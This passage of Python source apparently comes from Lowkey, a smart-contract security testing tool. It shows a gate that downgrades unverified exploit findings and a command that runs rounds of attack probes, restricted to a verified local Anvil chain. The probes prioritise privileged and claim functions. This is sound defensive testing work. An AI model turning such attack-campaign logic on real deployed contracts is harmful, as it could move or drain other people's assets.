                reason = "Sequential control rejected: " + "; ".join(str(x) for x in report_reasons)
            elif non_economic:
                reason = (
                    "Sequential control did not satisfy the declared pre-state, trace and "
                    "semantic requirements for this non-economic experiment."
                )
            else:
                reason = (
                    "Sequential control did not verify identical calls/state and a positive "
                    "attack-control delta."
                )
            gate = {
                "status": "passed" if exit_code == 0 else "failed",
                "exit_code": exit_code,
                "manifest": str(manifest_path.relative_to(root)),
                "same_calls_id": spec.get("same_calls_id"),
                "non_economic": non_economic,
                "control_status": control_report.get("status"),
                "control_delta": control_report.get("control_delta"),
                "same_prestate_verified": control_report.get("same_prestate_verified"),
                "same_entry_call_verified": control_report.get("same_entry_call_verified"),
                "semantic_invariant_verified": control_report.get("semantic_invariant_verified"),
                "control_reasons": report_reasons,
                "reason": reason,
            }
        except Exception as exc:
            gate = {"status": "failed", "reason": str(exc)}

    if gate["status"] == "passed":
        fidelity = result.detail.get("fidelity")
        if not isinstance(fidelity, dict) and result.evidence_path:
            try:
                evidence_path = Path(result.evidence_path).expanduser().resolve()
                evidence = json.loads(evidence_path.read_text(encoding="utf-8"))
                fidelity = evidence.get("fidelity")
            except (OSError, ValueError, json.JSONDecodeError):
                fidelity = None
        if not isinstance(fidelity, dict):
            gate["status"] = "fidelity-unavailable"
            gate["reason"] = "Automatic harness fidelity evidence is missing; refusing to promote the candidate."
        else:
            gate["fidelity"] = fidelity
            if not fidelity.get("confirmation_eligible", False):
                gate["promotion_stage"] = "SIMULATED_ONLY"
                gate["reason"] = "Control passed, but the generated harness is not independently block-pinned and cheatcode-free. This is a simulated break candidate, not a confirmed exploit."
                result.status = "SIMULATED_BREAK"

    if gate["status"] != "passed":
        result.break_condition = False
        result.status = "OBSERVED"
        result.summary = (
            "Candidate BREAK downgraded to OBSERVED: sequential control/fidelity gate did not pass. "
            + str(gate.get("reason") or "")
        )
    elif result.status == "SIMULATED_BREAK":
        result.summary = (
            "A behavioral break was reproduced in the controlled simulation. "
            "Fidelity checks are incomplete; this is not a realistic-profit or confirmed-impact result."
        )
    result.detail["control_gate"] = gate

    if result.evidence_path:
        try:
            evidence_path = Path(result.evidence_path).expanduser().resolve()
            if evidence_path.is_file():
                evidence = json.loads(evidence_path.read_text(encoding="utf-8"))
                evidence["control_gate"] = gate
                evidence["break_condition"] = bool(result.break_condition)
                evidence["verdict"] = "SIMULATED_BREAK" if result.status == "SIMULATED_BREAK" else ("BREAK" if result.break_condition else "OBSERVED")
                if not result.break_condition:
                    raw_output = str(evidence.get("output_tail") or "")
                    evidence["output_tail"] = re.sub(
                        r"LOWKEY_BREAK\s+true", "LOWKEY_BREAK false", raw_output, flags=re.I
                    )
                    evidence["control_downgrade_reason"] = gate.get("reason")
                evidence_path.write_text(json.dumps(evidence, indent=2, default=str) + "\n", encoding="utf-8")
        except (OSError, ValueError, json.JSONDecodeError):
            pass
    return result


def run(config, args=None, host=None):
    host = host or __import__("lowkey.lk", fromlist=["*"])
    args = list(args or [])
    try:
        opts = _parse_args(args)
    except (TypeError, ValueError) as exc:
        return host.fail(f"Error: {exc}")

    if opts.get("explain"):
        return _explain_evidence(opts["explain"], root=_root(host))

    if opts.get("help"):
        print(help_text())
        return 0

    if opts.get("catalog"):
        print("LOWKEY // BREAK FINDING CATALOG")
        print("===============================")
        for item in FINDING_PATTERNS:
            print(f"  {item.id:<12} [{item.family}] {item.title}")
            print(f"               LOGIC: {item.logic}")
        print()
        print(f"Total: {len(FINDING_PATTERNS)} recurring logic patterns")
        return 0

    project_info = _project_break_context(host)
    if project_info.get("break_backend") != "evm":
        return _run_native_backend(host, project_info, opts)

    try:
        rpc = _require_anvil(host, config)
    except Exception as exc:
        return host.fail(f"Error: {exc}")

    # Anvil compatibility alone is not execution authority. Every adversarial
    # snapshot, impersonation, balance setup and transaction below must belong
    # to the exact active Lowkey project session.
    identity_resolver = getattr(host, "_cast_rpc_network_identity", None)
    try:
        identity = identity_resolver(config, rpc) if callable(identity_resolver) else {}
    except Exception as exc:
        identity = {"managed_session_verified": False, "reason": f"identity resolution failed: {type(exc).__name__}"}
    if not isinstance(identity, dict) or identity.get("managed_session_verified") is not True:
        detail = str(identity.get("reason") or "selected endpoint is not a process-owned, identity-verified Lowkey Anvil session") if isinstance(identity, dict) else "managed network identity is unavailable"
        return host.fail(
            "lk break blocked before any RPC mutation: " + detail +
            ". Use `lk lab network use <name>` to select this project's managed Anvil session."
        )
    impact_recorder = getattr(host, "_record_operation_impact", None)
    if callable(impact_recorder):
        impact_recorder(
            "lk break campaign", "local-chain-write",
            boundary="MANAGED_LOCAL_EVM", mode="LOCAL_STATE_CHANGE",
            impacts=["BLOCKCHAIN_STATE_MUTATION", "ASSET_MOVEMENT", "PERMISSION_CHANGE"],
            risks=["PRIVILEGED", "POTENTIALLY_IRREVERSIBLE", "UNKNOWN_IMPACT"],
            rpc_url=rpc, network=identity, irreversible=True,
        )

    rng = random.Random(opts.get("seed", 1337))

    try:
        _cleanup_generated_harnesses(host)
        known_targets = _target_from_config(host, config)
        if opts.get("system"):
            targets = known_targets
        else:
            current = [item for item in known_targets if str(item.address).lower() == str(config.get("target") or "").lower()]
            targets = current[:1]
            if not targets and host.is_address(config.get("target")):
                targets = [Target(config.get("target_contract") or "Target", config["target"])]
        if not targets:
            if opts.get("auto"):
                print("No target is selected. Running the existing local lab setup...")
                host.run_lab(config, [])
                known_targets = _target_from_config(host, config)
                targets = known_targets[:1]
            if not targets:
                return host.fail(
                    "No live target selected. Run 'lk lab' or 'lk target <address>' first."
                )

        # A remembered address is not proof of a deployment. This guard applies
        # to both current-target and --system campaigns before ABI discovery or
        # any transaction can be attempted.
        targets, rejected_targets = _filter_runtime_targets(host, targets, rpc)
        for rejected in rejected_targets:
            print(
                f"[TARGET SKIPPED] {rejected['address']} — {rejected['reason']}",
                flush=True,
            )
        if not targets:
            reasons = "; ".join(item["reason"] for item in rejected_targets)
            return host.fail(
                "No selected target has verified runtime bytecode on the current Anvil RPC. "
                "Deploy the project to this Anvil instance or select an address shown as LIVE "
                "by 'lk targets'. " + reasons
            )
    except Exception as exc:
        return host.fail(f"Target discovery failed: {exc}")

    _print_banner(host, targets, opts, rpc, project_info)
    print("TARGET INVENTORY")
    print("----------------")
    for index, target in enumerate(targets, start=1):
        print(
            f"  {index}. {target.contract} @ {target.address} "
            f"[{target.source}]"
        )
    print()

    rounds = 0
    campaign_results: list[AttackResult] = []
    terminal_probes: set[tuple[str, str, str]] = set()
    try:
        while True:
            rounds += 1
            print(f"=== BREAK ROUND {rounds} ===")
            made_progress = False

            for target in targets:
                functions = _discover_functions(host, config, target)
                selected = _select_functions(functions, opts)
                if selected and not opts.get("function"):
                    contract_source = _source_function_body(project_info, "__contract_source__", target)
                    authority_names = _authority_principal_names(contract_source)

                    def _campaign_priority(item):
                        item_name = str(item.get("name") or "")
                        body = _source_function_body(project_info, item_name, target)
                        assignment = _authority_assignment(body, authority_names)
                        if assignment and item_name.lower() in {"receive", "fallback"}:
                            return (0, item_name.lower())
                        if assignment:
                            return (1, item_name.lower())
                        if CLAIM_RE.search(item_name):
                            return (2, item_name.lower())
                        return (3, item_name.lower())

                    selected = sorted(selected, key=_campaign_priority)
                if not selected:
                    print(f"[{target.contract}] No state-changing ABI functions found.")
                    continue

                if opts.get("function"):
                    display_functions = selected
                else:
                    # Keep one round focused: prioritize likely claims and privileged
                    # paths before expanding into the complete ABI surface on later rounds.
                    display_functions = selected if rounds > 1 else selected[:12]

                for fn in display_functions:
                    selection = _family_selection(
                        fn,
                        opts.get("family"),
                        project_info=project_info,
                        pattern_hint=opts.get("pattern"),
                        target=target,
                    )
                    families = list(selection)
                    if not families:
                        skipped = AttackResult(
                            family="none",
                            contract=target.contract,
                            address=target.address,
                            function=_format_signature(fn, host),
                            status="SKIPPED",
                            summary="No attack family matched this function's source/ABI evidence; no probe was generated.",
                            detail={
                                "reason_code": "no_applicable_attack_family",
                                "source": target.source,
                            },
                        )
                        campaign_results.append(skipped)
                        print(
                            f"[SKIPPED] {target.contract}::{skipped.function} "
                            "| no evidence-backed attack family; no execution"
                        )
                        continue

                    for family, basis in selection.items():
                        probe_key = (
                            str(target.address).lower(),
                            _format_signature(fn, host),
                            str(family),
                        )
                        if probe_key in terminal_probes:
                            print(
                                f"[SKIPPED] {target.contract}::{_format_signature(fn, host)} "
                                f"| {family} | already blocked by an unchanged prerequisite in an earlier round",
                                flush=True,
                            )
                            continue
                        made_progress = True
                        print(
                            f"[PROBING] {target.contract}::{_format_signature(fn, host)} "
                            f"| {family} | preparing and executing an isolated local experiment",
                            flush=True,
                        )
                        result = _safe_run_family(
                            host, config, rpc, target, fn, family, opts, rng, project_info
                        )
                        result = _apply_sequential_control(host, result, opts, rpc)
                        if _probe_is_terminal(result, fn):
                            terminal_probes.add(probe_key)
                        result.detail = result.detail or {}
                        result.detail["selection_evidence"] = basis
                        result.detail["target_source"] = target.source
                        campaign_results.append(result)

                        marker = ("SIMULATED BREAK" if result.status == "SIMULATED_BREAK"
                                  else ("!!! BREAK !!!" if result.break_condition else result.status))
                        print(
                            f"[{marker}] {target.contract}::{result.function or '-'} "
                            f"| {family:<12} | {result.summary}"
                        )
                        print(f"            Basis: {'; '.join(basis)}")
                        if result.evidence_path:
                            print(f"            Evidence: {result.evidence_path}")
                        refusal = (result.detail or {}).get("refusal")
                        if isinstance(refusal, dict):
                            print("            REFUSAL: " + json.dumps(refusal, sort_keys=True))

                        if result.break_condition:
                            evidence = _record_break(host, result)
                            print()
                            print("!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!")
                            print("LOWKEY // SIMULATED BREAK CONDITION REACHED" if result.status == "SIMULATED_BREAK"
                                  else "LOWKEY // CONCRETE BREAK CONDITION REACHED")
                            print("!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!")
                            print(f"Family   : {family}")
                            print(f"Function : {result.function}")
                            print(f"Evidence : {result.evidence_path or evidence}")
                            print("Status   : SIMULATION ONLY; block-pinned, cheatcode-free reproof and human review are still required."
                                  if result.status == "SIMULATED_BREAK"
                                  else "Status   : campaign stopped; inspect the harness and prove impact.")
                            report = _write_campaign_report(
                                host,
                                mode="indefinite" if opts.get("until_found") else "round-limited",
                                rounds=rounds,
                                targets=targets,
                                results=campaign_results,
                                termination="break_condition_reached",
                                message="Break campaign stopped after a break condition.",
                                terminal_result=result,
                            )
                            print(f"Campaign report: {report}")
                            return 0

            if not opts.get("until_found") and rounds >= max(1, opts.get("max_rounds", 1)):
                break

            if not made_progress:
                break

        report = _write_campaign_report(
            host,
            mode="indefinite" if opts.get("until_found") else "round-limited",
            rounds=rounds,
            targets=targets,
            results=campaign_results,
            termination="round_limit_or_no_progress",
            message="Break campaign completed without a concrete break.",
        )
        observed = sum(1 for item in campaign_results if item.status == "OBSERVED")
        blocked = sum(1 for item in campaign_results if item.status == "BLOCKED")
        skipped = sum(1 for item in campaign_results if item.status == "SKIPPED")
        lab_issues = sum(1 for item in campaign_results if item.status == "LAB_ISSUE")
        timeouts = sum(1 for item in campaign_results if item.status == "TIMEOUT")
        probes = len(campaign_results) - skipped
        print()
        print("LOWKEY // BREAK CAMPAIGN COMPLETE")
        print("=================================")
        print(f"Rounds   : {rounds}")
        print(f"Probes   : {probes}")
        print(f"Skipped  : {skipped} (not applicable; no harness generated)")
        print(f"Blocked  : {blocked}")
        print(f"Observed : {observed}")
        print(f"LabIssue : {lab_issues}")
        print(f"Timeouts : {timeouts}")
        print("Breaks   : 0")
        print(f"Report   : {report}")
        incomplete = blocked > 0 or lab_issues > 0 or timeouts > 0 or probes == 0
        if probes == 0:
            print("Conclusion: INCOMPLETE — no applicable probe was available; no safety conclusion is supported.")
        elif incomplete:
            print("Conclusion: INCOMPLETE — blocked/invalid/timeout probes mean this run cannot establish safety.")
        else:
            print("Conclusion: no concrete break condition was reached in this campaign; this is not a safety proof.")
        return 2 if incomplete else 0
    except KeyboardInterrupt:
        summary = {
            "mode": "interrupted",
            "rounds": rounds,
            "targets": [asdict(x) for x in targets],
            "results": [asdict(x) for x in campaign_results],
            "stopped_by": "Ctrl-C",
            "started_at": time.time(),
        }
        report = _write_json(host, "campaign_interrupted", summary)
        _emit(host, "break-stop", "Break campaign stopped by user.", summary)
        print()
        print()
        print("LOWKEY // BREAK CAMPAIGN STOPPED")
        print("================================")
        print("Reason   : Ctrl-C")
        print(f"Rounds   : {rounds}")
        print(f"Report   : {report}")
        _cleanup_generated_harnesses(host)
        print("No conclusion is implied by an interrupted campaign.")
        return 130
    except Exception as exc:
        _cleanup_generated_harnesses(host)
        _emit(host, "break-error", str(exc), {"error": str(exc)})
        return host.fail(f"Break engine failed: {exc}", 1)
